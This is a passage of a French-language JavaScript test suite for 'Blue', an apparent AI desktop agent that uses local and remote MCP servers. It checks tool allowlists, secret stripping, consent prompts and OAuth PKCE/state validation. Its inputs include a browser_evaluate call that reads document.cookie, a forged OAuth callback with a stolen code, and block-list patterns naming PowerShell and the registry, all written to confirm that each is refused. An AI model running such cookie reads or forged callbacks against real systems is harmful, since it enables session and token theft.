      /* l'environnement du poste, avec des secrets de Blue, d'AWS et d'Anthropic : aucun ne doit arriver au serveur */
      const envM = Object.assign({}, process.env, { FAUX_MCP_JOURNAL: jM, BLUE_PILOTE_CLE: 'cle-secrete', AWS_SECRET_ACCESS_KEY: 'aws-secret', ANTHROPIC_API_KEY: 'sk-secret' });
      const rL = M.reglages(['windows', 'edge', 'chrome'], dM, 'linux'), rW = M.reglages({ windows: true, edge: true }, dM, 'win32');
      const rX = M.reglages({ autre: { commande: 'x' }, 'Mauvais nom': true, perso: { commande: 'serveur-maison', arguments: ['--a'], outils: ['lire', 'ecrire'], env: { CLE_PERSO: 'v', BLUE_IA_CLE: 'non', AWS_PROFILE: 'non' } } }, dM, 'linux');
      const wSpec = rW.serveurs.find(s => s.nom === 'windows'), eSpec = rW.serveurs.find(s => s.nom === 'edge');
      chk(rL.serveurs.map(s => s.nom).join() === 'edge,chrome' && /ne marche que sous Windows/.test((rL.refus[0] || {}).raison || '')
        && !!wSpec && wSpec.commande === 'uvx' && wSpec.arguments.join(' ').startsWith('windows-mcp@0.8.9 serve --no-control --tools ') && !/PowerShell|Registry|FileSystem|Process|Clipboard|Notification/.test(wSpec.arguments.join(' ')) && wSpec.env.ANONYMIZED_TELEMETRY === 'false'
        && !!eSpec && eSpec.arguments.includes('msedge') && eSpec.arguments.includes('--no-webmcp') && eSpec.arguments.some(a => a === '@playwright/mcp@0.0.85') && eSpec.arguments[eSpec.arguments.indexOf('--user-data-dir') + 1].startsWith(dM)
        && rX.serveurs.length === 1 && rX.serveurs[0].nom === 'perso' && JSON.stringify(rX.serveurs[0].env) === '{"CLE_PERSO":"v"}' && rX.refus.length === 2,
        'les réglages « mcp » : Windows-MCP seulement sous Windows, avec la liste fermée de ses outils (ni PowerShell, ni le registre, ni les fichiers, ni les processus), sa prise de contrôle et sa télémétrie coupées ; Edge et Chrome par Playwright MCP, sans les outils des pages, leur profil dans les données de Blue ; un serveur réglé à la main avec la liste de ses outils, sans les secrets de Blue', { rL, rW: rW.serveurs.map(s => [s.nom, s.arguments]), rX });
      /* lancer sans shell, sous Windows : la recherche dans PATH, simulée sur des fichiers vides (rien n'est lancé) */
      const dW = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-mcp-win-')), bin = path.join(dW, 'bin'), nodeD = path.join(dW, 'node');
      fs.mkdirSync(bin); fs.mkdirSync(path.join(nodeD, 'node_modules', 'npm', 'bin'), { recursive: true });
      for (const f of [path.join(bin, 'uvx.exe'), path.join(bin, 'outil.bat'), path.join(nodeD, 'npx.cmd'), path.join(nodeD, 'node.exe'), path.join(nodeD, 'node_modules', 'npm', 'bin', 'npx-cli.js')]) fs.writeFileSync(f, '');
      const envW = { Path: bin + ';' + nodeD, PATHEXT: '.COM;.EXE;.BAT;.CMD' };
      const lw = n => { try { return M.lancement(n, ['a'], 'win32', envW); } catch (e) { return { erreur: e.message }; } };
      const uvx = lw('uvx'), npx = lw('npx'), bat = lw('outil'), rien = lw('absent');
      chk(uvx.fichier === path.join(bin, 'uvx.exe') && uvx.args.join() === 'a' && npx.fichier === path.join(nodeD, 'node.exe') && npx.args[0] === path.join(nodeD, 'node_modules', 'npm', 'bin', 'npx-cli.js') && npx.args[1] === 'a'
        && /script de commandes, que Blue ne lance pas/.test(bat.erreur || '') && /introuvable/.test(rien.erreur || '') && M.lancement('uvx', ['a'], 'linux', {}).fichier === 'uvx',
        'lancer un serveur MCP sans shell : sous Windows, uvx.exe tel quel, npx.cmd par node.exe et son script, tout autre .cmd ou .bat refusé, une commande absente dite ; ailleurs, le système cherche la commande', { uvx, npx, bat, rien });
      try { fs.rmSync(dW, { recursive: true, force: true }); } catch (e) { }
      /* le client contre le faux Playwright MCP : la poignée de main, ses outils permis seulement, ses demandes au client
         (un ping, un échantillonnage refusé), un appel, un outil interdit jamais appelé, un appel arrêté, une réponse trop
         longue coupée, une image, la chute du serveur */
      const specE = M.reglages(['edge'], dM, 'linux').serveurs[0]; specE.commande = process.execPath; specE.arguments = [FAUX, 'navigateur'];
      const sE = M.serveur(specE, { env: envM, version: '0.1.6' });
      let dE = null; try { dE = await sE.demarrer(null, 15000); } catch (e) { dE = { erreur: e.message }; }
      const permis = (dE.outils || []).map(o => o.name).sort().join(), defsE = dE.outils ? M.definitions(specE, dE.outils) : [];
      const nav = dE.outils ? M.versClaude(await sE.appeler('browser_navigate', { url: 'https://exemple.fr/' }).catch(e => ({ content: [{ type: 'text', text: 'erreur ' + e.message }] }))) : null;
      const evalE = await sE.appeler('browser_evaluate', { function: '() => document.cookie' }).then(() => 'appelé', e => e.message);
      const acE = new AbortController(), lent = sE.appeler('browser_wait_for', { text: 'jamais' }, acE.signal); setTimeout(() => acE.abort(), 150);
      const arretE = await lent.then(() => 'fini', e => e.arret ? 'arrêté' : e.message);
      const grand = M.versClaude(await sE.appeler('browser_snapshot', { target: 'grand' }).catch(() => null)), img = M.versClaude(await sE.appeler('browser_take_screenshot', {}).catch(() => null));
      const chute = await sE.appeler('browser_click', { target: 'crash' }).then(() => 'fini', e => e.message);
      await attendre(300);
      const jE = journalM(), lanceE = jE.find(x => x.quoi === 'lance') || {}, initE = jE.find(x => x.quoi === 'initialize') || {};
      const repPing = jE.find(x => x.quoi === 'reponse-client' && x.a === 'ping') || {}, repEch = jE.find(x => x.quoi === 'reponse-client' && x.a === 'sampling') || {};
      const schemaSnap = (defsE.find(d => d.name === 'edge__browser_snapshot') || {}).input_schema || {}, schemaCap = (defsE.find(d => d.name === 'edge__browser_take_screenshot') || {}).input_schema || {};
      chk(dE.info && dE.info.protocole === '2025-06-18' && dE.info.offerts === 10 && permis === 'browser_click,browser_navigate,browser_press_key,browser_snapshot,browser_tabs,browser_take_screenshot,browser_type,browser_wait_for'
        && defsE.every(d => /^edge__browser_/.test(d.name) && /^\[Edge\] /.test(d.description) && d.input_schema.type === 'object' && !('$schema' in d.input_schema)) && !('filename' in (schemaSnap.properties || {})) && !('filename' in (schemaCap.properties || {}))
        && JSON.stringify(lanceE.secrets) === '[]' && initE.client && initE.client.name === 'Blue' && initE.version === '2025-06-18' && JSON.stringify(repPing.result) === '{}' && repEch.error && repEch.error.code === -32601
        && jE.filter(x => x.quoi === 'liste').length === 2 && !!nav && /Page URL: https:\/\/exemple\.fr\//.test(nav.contenu[0].text) && evalE === 'outil non permis : browser_evaluate' && !jE.some(x => x.quoi === 'appel' && x.outil === 'browser_evaluate'),
        'le client MCP : la poignée de main (version du protocole, Blue), les outils de la liste permise seulement (ni browser_evaluate, ni browser_file_upload), sans « filename » dans leurs schémas ; le serveur ne reçoit aucun secret de Blue, d\'AWS ni d\'Anthropic ; un ping du serveur reçoit sa réponse, un échantillonnage est refusé ; un outil interdit n\'est jamais appelé', { info: dE.info || dE, permis, secrets: lanceE.secrets, initE, repPing, repEch, nav, evalE });
      chk(arretE === 'arrêté' && jE.some(x => x.quoi === 'annule') && !!grand && grand.contenu[0].text.length <= 40100 && /coupée par Blue/.test(grand.contenu[0].text) && !!img && img.images === 1 && img.contenu.some(c => c.type === 'image' && c.source.media_type === 'image/png')
        && /s'est arrêté \(code 3\) : boum : le navigateur est tombé/.test(chute) && !sE.vivant(),
        'un appel MCP arrêté l\'est aussi pour le serveur (notifications/cancelled) ; une réponse trop longue est coupée à 40 000 caractères ; une image devient une image pour Claude ; un serveur qui tombe le dit, avec la dernière ligne de son erreur', { arretE, grand: grand && grand.contenu[0].text.length, img: img && img.images, chute, vivant: sE.vivant() });
      sE.arreter();
      /* la boucle du pilotage avec les outils de Windows-MCP et d'Edge (deux faux serveurs) : ce qui est offert à Claude,
         et les garde-fous, tour après tour */
      const specN = M.reglages(['edge'], dM, 'linux').serveurs[0]; specN.commande = process.execPath; specN.arguments = [FAUX, 'navigateur'];
      const specW = M.reglages(['windows'], dM, 'win32').serveurs[0]; specW.commande = process.execPath; specW.arguments = [FAUX, 'windows'];
      const sN = M.serveur(specN, { env: envM }), sW = M.serveur(specW, { env: envM });
      const dN = await sN.demarrer(null, 15000).catch(e => ({ erreur: e.message })), dW2 = await sW.demarrer(null, 15000).catch(e => ({ erreur: e.message }));
      const prets = [[specN, dN, sN], [specW, dW2, sW]].filter(([, d]) => d.outils).map(([spec, d, s]) => ({ spec: spec, outils: d.outils, appeler: (o, a, sg) => s.appeler(o, a, sg) }));
      const vus = [], demandes = [], autour = [];
      const ecranM = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async () => ({ texte: 'OK' }),
        /* l'application sous un point : l'invite de commandes en [5, 5], le Bloc-notes ailleurs et au premier plan */
        destinataires: async c => { vus.push(JSON.parse(JSON.stringify(c))); return c.map(x => x.physique && x.physique[0] === 5 ? { nom: 'cmd' } : { nom: 'notepad' }); } };
      const outilM = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_m' + k, name: nom, input: entree || {} });
      const TOURS = [
        [outilM(1, 'edge__browser_navigate', { url: 'https://autorisee.exemple/' }), outilM(2, 'edge__browser_snapshot', {}), outilM(3, 'edge__browser_take_screenshot', {})],
        [outilM(4, 'edge__browser_navigate', { url: 'https://refusee.exemple/' }), outilM(5, 'edge__browser_snapshot', {})],
        [outilM(6, 'edge__browser_take_screenshot', { filename: 'capture.png' })],
        [outilM(7, 'windows__Click', { loc: [5, 5] })],
        [outilM(8, 'windows__App', { mode: 'launch_executable', executable: 'C:\\outils\\outil.exe', args: ['--tout'] })],
        [outilM(9, 'windows__App', { mode: 'launch', name: 'Invite de commandes' })],
        [outilM(10, 'windows__Type', { label: 0, text: 'Bonjour' }), outilM(11, 'windows__Shortcut', { shortcut: 'win+r' })],
        [outilM(12, 'edge__browser_evaluate', { function: '() => 1' }), outilM(13, 'windows__PowerShell', { command: 'Get-Process' })],
        [{ type: 'text', text: 'Fini.' }]
      ];
      const n0 = claude.requetes.length, nJ = journalM().length; claude.scenario = tour => TOURS[Math.min(tour, TOURS.length - 1)];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let resM = null;
      try {
        resM = await P.piloter({ tache: 'Ouvre https://autorisee.exemple/ et écris Bonjour dans le Bloc-notes', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, ecran: ecranM, plateforme: 'win32', progres: () => {},
          accord: async q => { demandes.push(q); return !/refusee\.exemple|invite de commandes|programme/i.test(q); }, mcp: prets, mcpAvant: m => autour.push('avant ' + m.outil), mcpApres: m => autour.push('après ' + m.outil) });
      } catch (e) { resM = { fin: 'exception', texte: e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      await attendre(300);
      const rqM = claude.requetes.slice(n0), noms = ((rqM[0] || {}).corps || {}).tools || [], sys = (((rqM[0] || {}).corps || {}).system || [])[0] || {};
      const resultat = id => { for (const r of rqM) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const texteDe = b => !b ? '' : typeof b.content === 'string' ? b.content : (b.content || []).map(c => c.text || '[' + c.type + ']').join(' ');
      const appels = journalM().slice(nJ).filter(x => x.quoi === 'appel').map(x => x.outil + (x.args.url ? ' ' + x.args.url : '') + (x.args.text ? ' ' + x.args.text : '') + (x.args.shortcut ? ' ' + x.args.shortcut : ''));
      const nomsOutils = noms.map(t => t.name || t.type);
      chk(resM.fin === 'fait' && nomsOutils.includes('edge__browser_navigate') && nomsOutils.includes('windows__Click') && nomsOutils.includes('windows__App') && !nomsOutils.some(n => /evaluate|file_upload|PowerShell|Registry/.test(n)) && nomsOutils[0] === 'computer_toolset_20260801'
        && /outils MCP, nommés « serveur__outil »/.test(sys.text || '') && !resultat('toolu_m1').is_error && /textbox "Nom"/.test(texteDe(resultat('toolu_m2'))) && (resultat('toolu_m3').content || []).some(c => c.type === 'image') && resM.captures === 2,
        'le pilotage reçoit les outils MCP réglés (ni ceux qui exécutent du code, ni PowerShell, ni le registre), et la consigne qui les dit ; une adresse de la tâche s\'ouvre sans carte, la page se lit, une capture du navigateur part comme une image (comptée)', { fin: resM.fin, texte: resM.texte, outils: nomsOutils, captures: resM.captures, r1: texteDe(resultat('toolu_m1')).slice(0, 120) });
      chk(demandes.some(q => /^ouvrir l'adresse « (https:\/\/)?refusee\.exemple\/? », qui n'est pas dans votre tâche$/.test(q)) && resultat('toolu_m4').is_error && /refuse que tu ouvres l'adresse/.test(texteDe(resultat('toolu_m4'))) && /la personne a refusé plus tôt dans ce tour/.test(texteDe(resultat('toolu_m5')))
        && resultat('toolu_m6').is_error && /n'écrit pas de fichier/.test(texteDe(resultat('toolu_m6')))
        && demandes.some(q => /^agir dans l'invite de commandes/.test(q)) && resultat('toolu_m7').is_error && vus.some(c => c.some(x => x.physique && x.physique.join() === '5,5'))
        && demandes.some(q => /^lancer le programme « C:\\outils\\outil\.exe --tout »$/.test(q)) && resultat('toolu_m8').is_error && demandes.some(q => /^ouvrir « Invite de commandes », un terminal, qui lance des commandes$/.test(q)) && resultat('toolu_m9').is_error
        && !resultat('toolu_m10').is_error && vus.some(c => c.some(x => x.clavier)) && demandes.some(q => /Windows\+R/.test(q)) && !resultat('toolu_m11').is_error
        && /Outil inconnu/.test(texteDe(resultat('toolu_m12'))) && /Outil inconnu/.test(texteDe(resultat('toolu_m13')))
        && appels.join(' | ') === 'browser_navigate https://autorisee.exemple/ | browser_snapshot | browser_take_screenshot | Type Bonjour | Shortcut win+r'
        && autour.filter(x => /^avant/.test(x)).length === 5 && autour.length === 10
        && (resM.fait || []).includes('ouvre autorisee.exemple/ (Edge)') && (resM.fait || []).includes('tape « Bonjour » (Windows-MCP)'),
        'les garde-fous tiennent les outils MCP : une adresse absente de la tâche attend l\'accord (refusée : rien n\'est ouvert, et le reste du tour n\'est pas joué) ; un fichier à écrire est refusé ; un clic qui irait à un terminal, un programme lancé par son chemin, un terminal lancé par son nom attendent l\'accord ; Windows+R aussi ; un outil interdit est inconnu ; seuls les appels permis atteignent les serveurs', { demandes, appels, vus, autour, fait: resM.fait, m4: texteDe(resultat('toolu_m4')).slice(0, 160), m6: texteDe(resultat('toolu_m6')).slice(0, 120), m12: texteDe(resultat('toolu_m12')) });
      /* les mêmes serveurs par l'IA d'NVIDIA, sans Claude (le propriétaire, 20/11/2026 : Windows-MCP n'avait jamais servi
         qu'avec Claude) : la boucle au format OpenAI offre leurs outils en fonctions, avec la consigne qui les dit ; la
         fenêtre se lit par son arbre (Snapshot), un texte se tape par son élément ; un clic qui irait à un terminal attend
         l'accord (refusé, il n'est pas joué, ni la suite du tour) ; un outil interdit est inconnu ; une adresse absente de la
         tâche attend l'accord ; seuls les appels permis atteignent les serveurs */
      const demandesO = [], nJO = journalM().length;
      const foM = await fauxOuvert(tour => [
        [appelO('w1', 'windows__Snapshot', {}), appelO('w2', 'windows__Type', { label: 0, text: 'Bonjour' })],
        [appelO('w3', 'windows__Click', { loc: [5, 5] }), appelO('w4', 'windows__Type', { label: 0, text: 'apres le refus' })],
        [appelO('w5', 'windows__PowerShell', { command: 'Get-Process' }), appelO('w6', 'edge__browser_evaluate', { function: '() => 1' })],
        [appelO('w7', 'edge__browser_navigate', { url: 'https://refusee.exemple/' })],
        [appelO('w8', 'terminer', { resume: 'J\'ai écrit Bonjour dans le Bloc-notes.' })]
      ][Math.min(tour, 4)]);
      let resO = null;
      try {
        resO = await P.piloter({ tache: 'écris Bonjour dans le Bloc-notes', ouvert: { url: foM.url, cle: 'nvapi-essai', modele: 'nvidia/nemotron-essai', nom: 'NVIDIA' }, ecran: ecranM, plateforme: 'win32', progres: () => {},
          accord: async q => { demandesO.push(q); return false; }, mcp: prets, mcpAvant: () => {}, mcpApres: () => {} });
      } catch (e) { resO = { fin: 'exception', texte: e.message }; }
      foM.fermer(); await attendre(300);
      const q0O = (foM.requetes[0] || {}).corps || {}, fnsO = (q0O.tools || []).map(x => x.function && x.function.name), sysO = ((q0O.messages || [])[0] || {}).content || '';
      const resultatO = id => { for (const r of foM.requetes) for (const m of ((r.corps || {}).messages || [])) if (m.role === 'tool' && m.tool_call_id === id) return String(m.content || ''); return null; };
      const appelsO = journalM().slice(nJO).filter(x => x.quoi === 'appel').map(x => x.outil + (x.args.text ? ' ' + x.args.text : '') + (x.args.url ? ' ' + x.args.url : ''));
      chk(resO && resO.fin === 'fait' && ['windows__Snapshot', 'windows__Click', 'windows__Type', 'windows__App', 'edge__browser_navigate', 'cliquer', 'taper', 'terminer'].every(n => fnsO.includes(n)) && !fnsO.some(n => /evaluate|file_upload|PowerShell|Registry/.test(n))
        && /outils MCP, nommés « serveur__outil »/.test(sysO) && /Zone de texte/.test(resultatO('w1') || '') && !/^Erreur|refus/i.test(resultatO('w2') || '')
        && demandesO.some(q => /^agir dans l'invite de commandes/.test(q)) && /refus/i.test(resultatO('w3') || '') && /plus tôt dans ce tour/.test(resultatO('w4') || '')
        && /outil inconnu/i.test(resultatO('w5') || '') && /outil inconnu/i.test(resultatO('w6') || '') && demandesO.some(q => /refusee\.exemple/.test(q))
        && appelsO.join(' | ') === 'Snapshot | Type Bonjour' && (resO.fait || []).includes('tape « Bonjour » (Windows-MCP)'),
        'Windows-MCP et Edge par l\'IA d\'NVIDIA, sans Claude : leurs outils offerts en fonctions (ni PowerShell, ni le code dans la page), la fenêtre lue par son arbre, un texte tapé par son élément ; un clic vers un terminal attend l\'accord (refusé : ni lui, ni la suite du tour) ; un outil interdit est inconnu ; une adresse absente de la tâche attend l\'accord ; seuls les appels permis atteignent les serveurs', { resO, fnsO, demandesO, appelsO, w1: resultatO('w1'), w3: resultatO('w3'), w4: resultatO('w4'), w5: resultatO('w5') });
      sN.arreter(); sW.arreter();
      await attendre(2600);
      try { fs.rmSync(dM, { recursive: true, force: true }); } catch (e) { }
    }
  }
  console.log('═══ LES CONNECTEURS : DES SERVEURS MCP DISTANTS (dans Node seul)');
  {
    /* le propriétaire, 18/11/2026 : « Salesforce, Microsoft 365 (Outlook, Teams, SharePoint, OneDrive, Word, Dataverse),
       Jira ». Le client distant (bureau/mcp-distant.cjs) contre un faux serveur MCP par HTTP et son faux serveur
       d'autorisation (verif/faux-mcp-distant.cjs) : les réglages, la connexion OAuth (découverte, enregistrement, PKCE, la
       ressource), le transport (la session, la version, un flux avec un ping), le renouvellement, ce qui est gardé, ce qui
       est refusé ; puis la boucle sans écran (bureau/pilote.cjs) : seulement leurs outils, la lecture passe, chaque
       modification attend l'accord */
    let D = null, M = null, P = null, FD = null;
    try { D = require(path.join(__dirname, '..', 'bureau', 'mcp-distant.cjs')); M = require(path.join(__dirname, '..', 'bureau', 'mcp.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); FD = require('./faux-mcp-distant.cjs'); } catch (e) { }
    if (!D || !M || !P || !FD || typeof M.reglages({}, os.tmpdir(), 'linux').distants === 'undefined') chk(false, 'les connecteurs (bureau/mcp-distant.cjs) se chargent');
    else {
      const rC = M.reglages({ jira: true, salesforce: { client: 'cle-eca', serveur: 'sobject-reads', sandbox: true }, m365: { url: 'https://mcp.contoso.exemple/mcp' }, local: { url: 'http://127.0.0.1:9/mcp' } }, os.tmpdir(), 'linux', { microsoft: { client: MS_CLIENT, locataire: 'contoso' } });
      const rE = M.reglages({ salesforce: true, m365: { url: 'https://x.exemple/mcp' }, local: { url: 'http://127.0.0.1:9/mcp' }, a: { url: 'https://a.exemple/mcp' }, b: { url: 'https://b.exemple/mcp' }, c: { url: 'https://c.exemple/mcp' }, d: { url: 'https://d.exemple/mcp' } }, os.tmpdir(), 'linux', { essai: true });
      const de = (r, n) => r.distants.find(x => x.nom === n) || {};
      chk(de(rC, 'jira').url === 'https://mcp.atlassian.com/v2/mcp' && de(rC, 'salesforce').url === 'https://api.salesforce.com/platform/mcp/v1/sandbox/sobject-reads' && de(rC, 'salesforce').client === 'cle-eca'
        && de(rC, 'm365').client === MS_CLIENT && de(rC, 'm365').autorisation === 'https://login.microsoftonline.com/contoso/v2.0' && de(rC, 'm365').ressource === false && (de(rC, 'm365').plus || []).includes('offline_access')
        && rC.distants.every(x => x.distant && !x.ecran) && !rC.serveurs.length && rC.refus.some(x => x.nom === 'local' && /https/.test(x.raison))
        && rE.refus.some(x => x.nom === 'Salesforce' && /client/.test(x.raison)) && rE.refus.some(x => x.nom === 'Microsoft 365' && /client/.test(x.raison)) && rE.distants.map(x => x.nom).join() === 'local,a,b,c' && rE.refus.some(x => /quatre connecteurs au plus/.test(x.raison)),
        'les réglages des connecteurs : Jira sur le serveur d\'Atlassian, Salesforce par le nom de son serveur et la clé de son application cliente, Microsoft 365 avec le client et le locataire de « microsoft » (sans le paramètre « resource », qu\'Entra refuse) ; https seulement (http sur le poste en essai) ; quatre au plus', { rC, rE });
      const fd = FD.creer(); await fd.ecouter();
      let garde = null; const connexions = [];
      const opD = { essai: true, version: '0.1.7', ouvrir: url => { connexions.push(url); setTimeout(() => suivre(url), 20); }, lire: () => garde, garder: t => { garde = t; } };
      const spec = D.distant('jira', { url: fd.url() }, { essai: true }).spec;
      const s1 = D.serveurDistant(spec, opD);
      const d1 = await s1.demarrer(null).catch(e => ({ erreur: e.message }));
      const lu = d1.outils ? await s1.appeler('searchIssues', { jql: 'assignee = currentUser()' }).catch(e => ({ erreur: e.message })) : null;
      const q1 = connexions[0] ? Object.fromEntries(new URL(connexions[0]).searchParams) : {}, tok1 = fd.etat.jetons[0] || {}, enr = fd.etat.enregistres[0] || {};
      const posts = fd.etat.demandes.filter(x => x.methode === 'POST' && x.chemin === '/mcp');
      chk(!!d1.info && d1.info.nom === 'faux-jira' && (d1.outils || []).map(o => o.name).join() === 'searchIssues,getIssue,createIssue,addComment' && JSON.stringify(s1.sorte) === '{"searchIssues":"voir","getIssue":"voir","createIssue":"ecrit","addComment":"ecrit"}'
        && connexions.length === 1 && q1.code_challenge_method === 'S256' && q1.resource === fd.url() && q1.scope === 'read:jira-work write:jira-work' && /^http:\/\/127\.0\.0\.1:\d+\/$/.test(q1.redirect_uri || '')
        && enr.client_name === 'Blue' && enr.token_endpoint_auth_method === 'none' && tok1.grant_type === 'authorization_code' && tok1.resource === fd.url() && !!tok1.code_verifier
        && posts.length >= 5 && posts[0].jeton === '' && posts.slice(1).every(x => /^acces-/.test(x.jeton)) && posts[1].session === '' && posts.slice(2).every(x => /^sess-/.test(x.session) && x.version === '2025-06-18')
        && fd.etat.pings.length === 1 && JSON.stringify(fd.etat.pings[0].result) === '{}' && /BLUE-12/.test(JSON.stringify(lu)) && typeof garde === 'string' && /renouv-/.test(garde) && !/acces-/.test(garde),
        'un connecteur se connecte comme MCP le décrit : un 401 désigne ses métadonnées, Blue s\'enregistre (un client public, sans secret), la personne se connecte dans son navigateur (PKCE S256, la ressource et les portées annoncées), le code revient sur le poste ; puis la session et la version accompagnent chaque message, un ping glissé dans le flux reçoit sa réponse, ce qui lit est marqué lecture ; seul le jeton de renouvellement est rendu à garder', { info: d1.info || d1, sorte: s1.sorte, q1, enr, tok1, posts: posts.map(x => [x.jeton.slice(0, 7), x.session.slice(0, 5), x.version]), pings: fd.etat.pings, garde });
      fd.revoquer();
      const lu2 = await s1.appeler('getIssue', { key: 'BLUE-12' }).catch(e => ({ erreur: e.message }));
      s1.arreter(); await attendre(200);
      const s2 = D.serveurDistant(spec, opD), d2 = await s2.demarrer(null).catch(e => ({ erreur: e.message })), n2 = connexions.length;
      s2.arreter(); await attendre(200);
      chk(/la connexion échoue/.test(JSON.stringify(lu2)) && fd.etat.jetons.map(x => x.grant_type).join() === 'authorization_code,refresh_token,refresh_token' && fd.etat.fins.length === 2 && !!d2.outils && n2 === 1 && fd.etat.enregistres.length === 1,
        'un jeton d\'accès refusé (401) se renouvelle une fois, sans nouvelle connexion ; une session finie se ferme (DELETE) ; une autre fois, Blue repart du jeton gardé, sans rouvrir le navigateur', { lu2, jetons: fd.etat.jetons.map(x => x.grant_type), fins: fd.etat.fins, n2, enregistres: fd.etat.enregistres.length });
      /* un retour falsifié (« state » faux) : refusé, aucun code échangé ; la personne qui refuse ; une connexion oubliée par
         le service : le renouvellement refusé, Blue l'oublie aussi ; une ressource qui se dit ailleurs ; http hors du poste */
      const avantJ = fd.etat.jetons.length;
      const s3 = D.serveurDistant(spec, Object.assign({}, opD, { lire: () => null, attente: 1500, ouvrir: url => { const r = new URL(new URL(url).searchParams.get('redirect_uri')); r.searchParams.set('code', 'code-vole'); r.searchParams.set('state', 'faux'); suivre(r.toString()).then(x => { s3.faux = x.statut; }); } }));
      const e3 = await s3.demarrer(null).then(() => 'connecté', e => e.message);
      fd.etat.refuser = true; fd.oublier();
      const s4 = D.serveurDistant(spec, opD), e4 = await s4.demarrer(null).then(() => 'connecté', e => e.message);
      fd.etat.refuser = false;
      const ailleurs = http.createServer((rq, rs) => { if (rq.url === '/.well-known/oauth-protected-resource/mcp') { rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ resource: 'https://ailleurs.exemple/mcp', authorization_servers: [fd.url().replace('/mcp', '/as')] })); } rs.writeHead(401, { 'WWW-Authenticate': 'Bearer resource_metadata="http://127.0.0.1:' + ailleurs.address().port + '/.well-known/oauth-protected-resource/mcp"' }); rs.end(); });
      await new Promise(r => ailleurs.listen(0, '127.0.0.1', r));
      const n5 = connexions.length, s5 = D.serveurDistant(Object.assign({}, spec, { url: 'http://127.0.0.1:' + ailleurs.address().port + '/mcp' }), Object.assign({}, opD, { lire: () => null })), e5 = await s5.demarrer(null).then(() => 'connecté', e => e.message);
      ailleurs.close();
      const e6 = await D.serveurDistant(spec, Object.assign({}, opD, { essai: false, lire: () => null })).demarrer(null).then(() => 'connecté', e => e.message);
      chk(/n'a pas abouti/.test(e3) && s3.faux === 400 && !fd.etat.jetons.slice(avantJ).some(x => x.code === 'code-vole') && /refusée ou abandonnée/.test(e4) && garde === null
        && /annonce une autre ressource/.test(e5) && connexions.length === n5 && /https seulement/.test(e6),
        'un retour qui ne porte pas le « state » attendu est refusé, et son code n\'est jamais échangé ; une connexion refusée par la personne est dite ; un renouvellement refusé fait oublier le jeton gardé ; un serveur qui annonce une autre ressource que lui-même n\'ouvre pas le navigateur ; hors du poste, http est refusé', { e3, faux: s3.faux, e4, garde, e5, e6 });
      /* la boucle sans écran : les seuls outils du connecteur, pas d'image ni de toolset ; la lecture sans carte ; une
         création refusée n'est jamais appelée ; un commentaire accepté l'est, avec ses arguments sur la carte */
      garde = null; const s6 = D.serveurDistant(spec, opD), d6 = await s6.demarrer(null).catch(e => ({ erreur: e.message }));
      const outilC = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_' + k, name: nom, input: entree || {} });
      const TOURS = [[outilC('c1', 'jira__searchIssues', { jql: 'status = Open' })], [outilC('c2', 'jira__createIssue', { project: 'BLUE', summary: 'Bug d\'export' })], [outilC('c3', 'jira__addComment', { key: 'BLUE-12', body: 'Vu, je regarde.' })], [{ type: 'text', text: 'Vous avez deux tickets ouverts.' }]];
      const demandesC = [], appels0 = fd.etat.appels.length, n0 = claude.requetes.length;
      claude.scenario = tour => TOURS[Math.min(tour, TOURS.length - 1)];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let resC = null;
      try { resC = await P.piloter({ tache: 'Dans Jira, quels sont mes tickets ouverts ?', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, sansEcran: true, ecran: null, progres: () => {}, mcp: d6.outils ? [{ spec: spec, outils: d6.outils, sorte: s6.sorte, appeler: (o, a, sg) => s6.appeler(o, a, sg) }] : [],
        accord: async (a, d) => { demandesC.push([a, d]); return /addComment/.test(a); } }); } catch (e) { resC = { fin: 'exception', texte: e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      s6.arreter();
      const rqC = claude.requetes.slice(n0), c0 = (rqC[0] || {}).corps || {}, outilsC = (c0.tools || []).map(t => t.name || t.type), m0 = JSON.stringify((c0.messages || [])[0] || {});
      const resultatC = id => { for (const r of rqC) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const txtC = b => !b ? '' : typeof b.content === 'string' ? b.content : (b.content || []).map(c => c.text || '').join(' ');
      chk(resC.fin === 'fait' && resC.texte === 'Vous avez deux tickets ouverts.' && resC.captures === 0 && resC.actions === 2 && outilsC.length === 4 && outilsC.every(n => /^jira__/.test(n))
        && /outils professionnels/.test(((c0.system || [])[0] || {}).text || '') && !/"image"/.test(m0) && /La demande : Dans Jira, quels sont mes tickets ouverts \?/.test(m0)
        && /BLUE-15/.test(txtC(resultatC('toolu_c1'))) && resultatC('toolu_c2').is_error && /refusé cet appel/.test(txtC(resultatC('toolu_c2'))) && /Commentaire ajouté/.test(txtC(resultatC('toolu_c3')))
        && fd.etat.appels.slice(appels0).map(x => x.outil).join() === 'searchIssues,addComment'
        && demandesC.length === 2 && demandesC[0][0] === 'faire « Créer un ticket » dans Jira' && demandesC[0][1] === 'project : BLUE\nsummary : Bug d\'export' && /^faire « addComment » dans Jira$/.test(demandesC[1][0]) && /body : Vu, je regarde\./.test(demandesC[1][1])
        && JSON.stringify(resC.fait) === '["« addComment » (Jira)"]',
        'sans écran : Claude n\'a que les outils du connecteur (ni toolset, ni capture), la demande en texte ; la lecture passe sans carte ; chaque appel qui modifie attend l\'accord, avec ses arguments : refusé, rien n\'est créé, et Claude le sait ; accepté, il est fait, et compté', { fin: resC.fin, texte: resC.texte, actions: resC.actions, captures: resC.captures, outilsC, demandesC, appels: fd.etat.appels.slice(appels0).map(x => x.outil), fait: resC.fait });
